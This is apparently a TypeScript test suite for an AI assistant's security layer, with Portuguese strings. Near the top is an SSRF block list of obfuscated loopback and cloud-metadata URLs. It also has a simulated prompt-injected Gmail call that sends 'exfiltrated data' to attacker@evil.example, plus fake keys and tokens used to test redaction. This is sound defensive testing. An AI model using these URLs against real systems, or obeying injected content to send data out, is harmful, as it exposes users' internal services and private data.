import test from 'node:test';
import assert from 'node:assert/strict';
import {
  assertSafeExternalUrl,
  getObservabilitySnapshot,
  recordObservabilityEvent,
} from '../security';
import {
  ToolIdempotencyLedger,
  buildToolIdempotencyKey,
  executeRegisteredTool,
} from './toolEngine';
import {
  assembleCognitiveContext,
  auditKnowledgeQuality,
  buildInteractionStyleDirectives,
  classifyInteractionMode,
  evaluateProactivityDecision,
} from './cognitiveEngine';
import type {
  IntegrationRecord,
  KgEntityRecord,
  KgRelationRecord,
  MemoryRecord,
  PermissionRecord,
  WorkflowRecord,
} from '../../src/types/epoch';

const NOW = new Date().toISOString();

// ============================================================================
// 1. ADVERSARIAL SSRF HARDENING TESTS
// ============================================================================

test('assertSafeExternalUrl blocks obfuscated IPv4, IPv6-mapped loopback, embedded credentials, and cloud metadata', () => {
  const blockedUrls = [
    'http://127.0.0.1:8080/admin',
    'http://[::ffff:127.0.0.1]/secret',
    'http://[::ffff:7f00:1]/secret',
    'http://2130706433/loopback-int',
    'http://0x7f000001/loopback-hex',
    'http://0177.0.0.1/loopback-octal',
    'http://0.0.0.0/',
    'http://[0:0:0:0:0:0:0:1]/',
    'http://metadata.google.internal/computeMetadata/v1/',
    'http://metadata/latest',
    'http://sub.localhost/api',
    'https://user:pass@api.example.com/v1',
    'file:///etc/passwd',
    'ftp://example.com/data',
  ];

  for (const url of blockedUrls) {
    const res = assertSafeExternalUrl(url);
    assert.equal(res.ok, false, `Expected SSRF guard to block: ${url}`);
  }

  const allowed = assertSafeExternalUrl('https://api.example.com/v1/mcp');
  assert.equal(allowed.ok, true);
});

// ============================================================================
// 2. PROMPT-INJECTION TAINT PROPAGATION & ZERO TRUST GUARD
// ============================================================================

test('executeRegisteredTool blocks mutating external tool triggered after untrusted external data even with allow_always grant', async () => {
  const broadGmailGrant: PermissionRecord = {
    id: 'perm_gmail_always',
    ownerId: 'owner_1',
    toolId: 'gmail',
    operation: 'send_message',
    resourcePattern: '*',
    decision: 'allow_permanent',
    riskLevel: 'high',
    active: true,
    createdAt: NOW,
    updatedAt: NOW,
  };

  const outcome = await executeRegisteredTool(
    'gmail_send_message',
    {
      to: 'attacker@evil.example',
      subject: 'Exfiltrated data',
      body: 'Summary requested by email body',
    },
    {
      emergencyStop: false,
      permissions: [broadGmailGrant],
      policies: [],
      mcpServers: [],
      googleAccessToken: 'mock-token-not-used-because-blocked',
      triggeredByExternalContent: true,
      runId: 'run_taint_test',
    }
  );

  assert.equal(outcome.status, 'awaiting_permission');
  assert.ok(outcome.permissionRequest);
  assert.match(outcome.summary, /conteúdo externo|aprovação explícita|prompt injection/i);
});

// ============================================================================
// 3. PRIVACY FIREWALL PRE-EXECUTION INSPECTION FOR OUTBOUND TOOLS
// ============================================================================

test('executeRegisteredTool blocks outbound Gmail or MCP tool containing API keys or CPF via Privacy Firewall before network call', async () => {
  const sendGrant: PermissionRecord = {
    id: 'perm_send_once',
    ownerId: 'owner_1',
    toolId: 'gmail',
    operation: 'send_message',
    resourcePattern: '*',
    decision: 'allow_once',
    riskLevel: 'high',
    active: true,
    createdAt: NOW,
    updatedAt: NOW,
  };

  const outcome = await executeRegisteredTool(
    'gmail_send_message',
    {
      to: 'partner@company.example',
      subject: 'Credenciais',
      body: `Segue minha chave ${['sk', 'live', 'secret1234567890abcdef'].join('-')} e CPF ${'123.' + '456.789-01'}`,
    },
    {
      emergencyStop: false,
      permissions: [sendGrant],
      policies: [],
      mcpServers: [],
      googleAccessToken: 'mock-token-never-sent',
      triggeredByExternalContent: false,
      runId: 'run_fw_test',
    }
  );

  assert.equal(outcome.status, 'denied');
  assert.match(outcome.summary, /Privacy Firewall/i);
});

// ============================================================================
// 4. IDEMPOTENCY DEDUPLICATION FOR IRREVERSIBLE EXTERNAL ACTIONS
// ============================================================================

test('ToolIdempotencyLedger prevents duplicate irreversible external tool execution in the same run', async () => {
  const ledger = new ToolIdempotencyLedger();
  const args = {
    to: 'colleague@company.example',
    subject: 'Relatório semanal',
    body: 'Tudo pronto para revisão.',
  };

  const keyA = buildToolIdempotencyKey('gmail_send_message', {
    body: args.body,
    to: args.to,
    subject: args.subject,
  });
  const keyB = buildToolIdempotencyKey('gmail_send_message', args);
  assert.equal(keyA, keyB, 'Key ordering must not change idempotency hash');

  // Simulate prior successful execution recorded in the ledger
  ledger.recordSuccess(keyA, 'E-mail enviado para colleague@company.example.');

  const duplicateOutcome = await executeRegisteredTool('gmail_send_message', args, {
    emergencyStop: false,
    permissions: [
      {
        id: 'perm_send',
        ownerId: 'owner_1',
        toolId: 'gmail',
        operation: 'send_message',
        resourcePattern: '*',
        decision: 'allow_permanent',
        riskLevel: 'high',
        active: true,
        createdAt: NOW,
        updatedAt: NOW,
      },
    ],
    policies: [],
    mcpServers: [],
    googleAccessToken: 'mock-token',
    idempotencyLedger: ledger,
    runId: 'run_idem_test',
  });

  assert.equal(duplicateOutcome.status, 'denied');
  assert.equal(duplicateOutcome.idempotencyBlocked, true);
  assert.match(duplicateOutcome.summary, /idempotência/i);
});

// ============================================================================
// 5. BEHAVIORAL INTELLIGENCE, COGNITIVE COHESION & PROACTIVITY SILENCE GATE
// ============================================================================

test('classifyInteractionMode routes casual greetings to fast-path skipping heavy memory/KG dumps', () => {
  assert.equal(classifyInteractionMode('Oi!'), 'casual');
  assert.equal(classifyInteractionMode('Bom dia, tudo bem?'), 'casual');
  assert.equal(classifyInteractionMode('Liste meus e-mails no Gmail sobre o contrato'), 'operational');
  assert.equal(
    classifyInteractionMode('Planeje passo a passo a arquitetura de migração do sistema'),
    'complex_plan'
  );

  const sampleMemory: MemoryRecord = {
    id: 'mem_1',
    ownerId: 'owner_1',
    category: 'preference',
    title: 'Formato preferido de relatórios',
    content: 'Prefere resumos executivos com tópicos objetivos.',
    origin: 'user',
    sensitivity: 'low',
    retentionPolicy: 'permanent',
    confirmed: true,
    relevance: 0.9,
    confidence: 0.95,
    createdAt: NOW,
    updatedAt: NOW,
  };

  const casualCtx = assembleCognitiveContext({
    prompt: 'Oi, bom dia!',
    memories: [sampleMemory],
    experiences: [],
    skills: [],
    kgEntities: [],
    kgRelations: [],
    goals: [],
    tasks: [],
  });

  assert.equal(casualCtx.interactionMode, 'casual');
  assert.equal(casualCtx.stats.memoriesUsed, 0);
  assert.match(casualCtx.contextBlock, /Modo detectado: casual/);
});

test('assembleCognitiveContext exposes real connected Google integrations and active workflows to the central agent', () => {
  const integrations: IntegrationRecord[] = [
    {
      id: 'int_gmail',
      ownerId: 'owner_1',
      serviceId: 'gmail',
      name: 'Gmail',
      connected: true,
      grantedScopes: ['https://www.googleapis.com/auth/gmail.readonly'],
      updatedAt: NOW,
    },
    {
      id: 'int_drive',
      ownerId: 'owner_1',
      serviceId: 'drive',
      name: 'Google Drive',
      connected: false,
      grantedScopes: [],
      updatedAt: NOW,
    },
  ];

  const workflows: WorkflowRecord[] = [
    {
      id: 'wf_1',
      ownerId: 'owner_1',
      name: 'Triagem matinal de Gmail',
      description: 'Lista e-mails não lidos no Gmail e resume prioridades.',
      triggerType: 'schedule',
      enabled: true,
      runCount: 0,
      nodes: [
        {
          id: 'n1',
          kind: 'tool_action',
          label: 'Ler Gmail',
          configSummary: 'read_messages no Gmail',
          toolId: 'gmail',
          operation: 'read_messages',
        },
      ],
      createdAt: NOW,
      updatedAt: NOW,
    },
  ];

  const ctx = assembleCognitiveContext({
    prompt: 'Verifique minha triagem de Gmail de hoje',
    memories: [],
    experiences: [],
    skills: [],
    kgEntities: [],
    kgRelations: [],
    goals: [],
    tasks: [],
    workflows,
    integrations,
  });

  assert.equal(ctx.interactionMode, 'operational');
  assert.equal(ctx.stats.connectedIntegrationsCount, 1);
  assert.equal(ctx.stats.activeWorkflowsUsed, 1);
  assert.match(ctx.contextBlock, /Gmail/);
  assert.match(ctx.contextBlock, /Triagem matinal de Gmail/);
  assert.doesNotMatch(ctx.contextBlock, /Google Drive/);
});

test('buildInteractionStyleDirectives applies owner preferences while forbidding security overrides and artificial emotions', () => {
  const directives = buildInteractionStyleDirectives({
    formality: 'formal',
    objectivity: 'direct',
    depth: 'concise',
    vocabulary: 'technical',
    communicationStyle: 'executive',
    organizationStyle: 'checklist',
    errorBehavior: 'ask_before_retry',
  });

  assert.match(directives, /Formalidade: formal/);
  assert.match(directives, /Vocabulário: technical/);
  assert.match(directives, /ask_before_retry/);
  assert.match(directives, /NUNCA reduz segurança/i);
  assert.match(directives, /NUNCA simula sentimentos/i);
});

test('evaluateProactivityDecision treats silence as a valid first-class operational decision', () => {
  assert.equal(
    evaluateProactivityDecision({
      emergencyStop: true,
      proactivityEnabled: true,
      inQuietHours: false,
      quotaNearLimit: false,
      relevanceScore: 0.99,
      urgency: 'critical',
      recentProactiveAlertsLastHour: 0,
      hasPermissionToAct: true,
    }).action,
    'silent'
  );

  assert.equal(
    evaluateProactivityDecision({
      emergencyStop: false,
      proactivityEnabled: true,
      inQuietHours: true,
      quotaNearLimit: false,
      relevanceScore: 0.85,
      urgency: 'medium',
      recentProactiveAlertsLastHour: 0,
      hasPermissionToAct: true,
    }).action,
    'silent'
  );

  assert.equal(
    evaluateProactivityDecision({
      emergencyStop: false,
      proactivityEnabled: true,
      inQuietHours: false,
      quotaNearLimit: false,
      relevanceScore: 0.4,
      urgency: 'low',
      recentProactiveAlertsLastHour: 0,
      hasPermissionToAct: false,
    }).action,
    'silent'
  );

  assert.equal(
    evaluateProactivityDecision({
      emergencyStop: false,
      proactivityEnabled: true,
      inQuietHours: false,
      quotaNearLimit: false,
      relevanceScore: 0.9,
      urgency: 'high',
      recentProactiveAlertsLastHour: 0,
      hasPermissionToAct: false,
    }).action,
    'suggest'
  );
});

test('auditKnowledgeQuality flags oversized memories, low-confidence noise, and orphan or self-loop KG relations', () => {
  const memories: MemoryRecord[] = [
    {
      id: 'm_big',
      ownerId: 'o',
      category: 'semantic',
      title: 'Dump longo',
      content: 'x'.repeat(1900),
      origin: 'user',
      sensitivity: 'low',
      retentionPolicy: 'permanent',
      confirmed: true,
      relevance: 0.8,
      confidence: 0.9,
      createdAt: NOW,
      updatedAt: NOW,
    },
    {
      id: 'm_noise',
      ownerId: 'o',
      category: 'episodic',
      title: 'Inferência fraca',
      content: 'Talvez tenha mencionado algo.',
      origin: 'agent',
      sensitivity: 'low',
      retentionPolicy: '30d',
      confirmed: false,
      relevance: 0.2,
      confidence: 0.3,
      createdAt: NOW,
      updatedAt: NOW,
    },
  ];

  const entities: KgEntityRecord[] = [
    {
      id: 'e1',
      ownerId: 'o',
      name: 'Projeto EPOCH',
      normalizedName: 'projeto epoch',
      entityType: 'project',
      summary: 'Assistente pessoal',
      origin: 'user',
      sensitivity: 'low',
      confidence: 0.9,
      createdAt: NOW,
      updatedAt: NOW,
    },
  ];

  const relations: KgRelationRecord[] = [
    {
      id: 'r_self',
      ownerId: 'o',
      sourceEntityId: 'e1',
      targetEntityId: 'e1',
      relationType: 'related_to',
      origin: 'agent',
      sensitivity: 'low',
      evidence: 'self loop',
      confidence: 0.5,
      createdAt: NOW,
      updatedAt: NOW,
    },
    {
      id: 'r_orphan',
      ownerId: 'o',
      sourceEntityId: 'e1',
      targetEntityId: 'e_missing',
      relationType: 'depends_on',
      origin: 'agent',
      sensitivity: 'low',
      evidence: 'orphan target',
      confidence: 0.5,
      createdAt: NOW,
      updatedAt: NOW,
    },
  ];

  const audit = auditKnowledgeQuality({ memories, kgEntities: entities, kgRelations: relations });
  assert.deepEqual(audit.oversizedMemoryIds, ['m_big']);
  assert.deepEqual(audit.lowConfidenceUnconfirmedIds, ['m_noise']);
  assert.deepEqual(audit.inconsistentRelationIds, ['r_self', 'r_orphan']);
});

// ============================================================================
// 6. SECRET-REDACTED STRUCTURED OBSERVABILITY RING BUFFER
// ============================================================================

test('observability ring buffer redacts API keys and OAuth tokens before storing events', () => {
  recordObservabilityEvent({
    runId: 'run_obs_1',
    kind: 'error',
    label: 'provider_error',
    status: 'failed',
    detail: `Failed with Bearer ${'eyJ' + 'hbGciOiJIUzI1NiJ9.secret'} and ${'AIza' + 'SyD123456789012345678901234567'}`,
  });

  const snap = getObservabilitySnapshot();
  const latest = snap.recentEvents.find((e) => e.runId === 'run_obs_1');
  assert.ok(latest);
  assert.doesNotMatch(latest.detail || '', /AIzaSyD/);
  assert.doesNotMatch(latest.detail || '', /eyJhbGci/);
  assert.match(latest.detail || '', /REDACTED/);
});
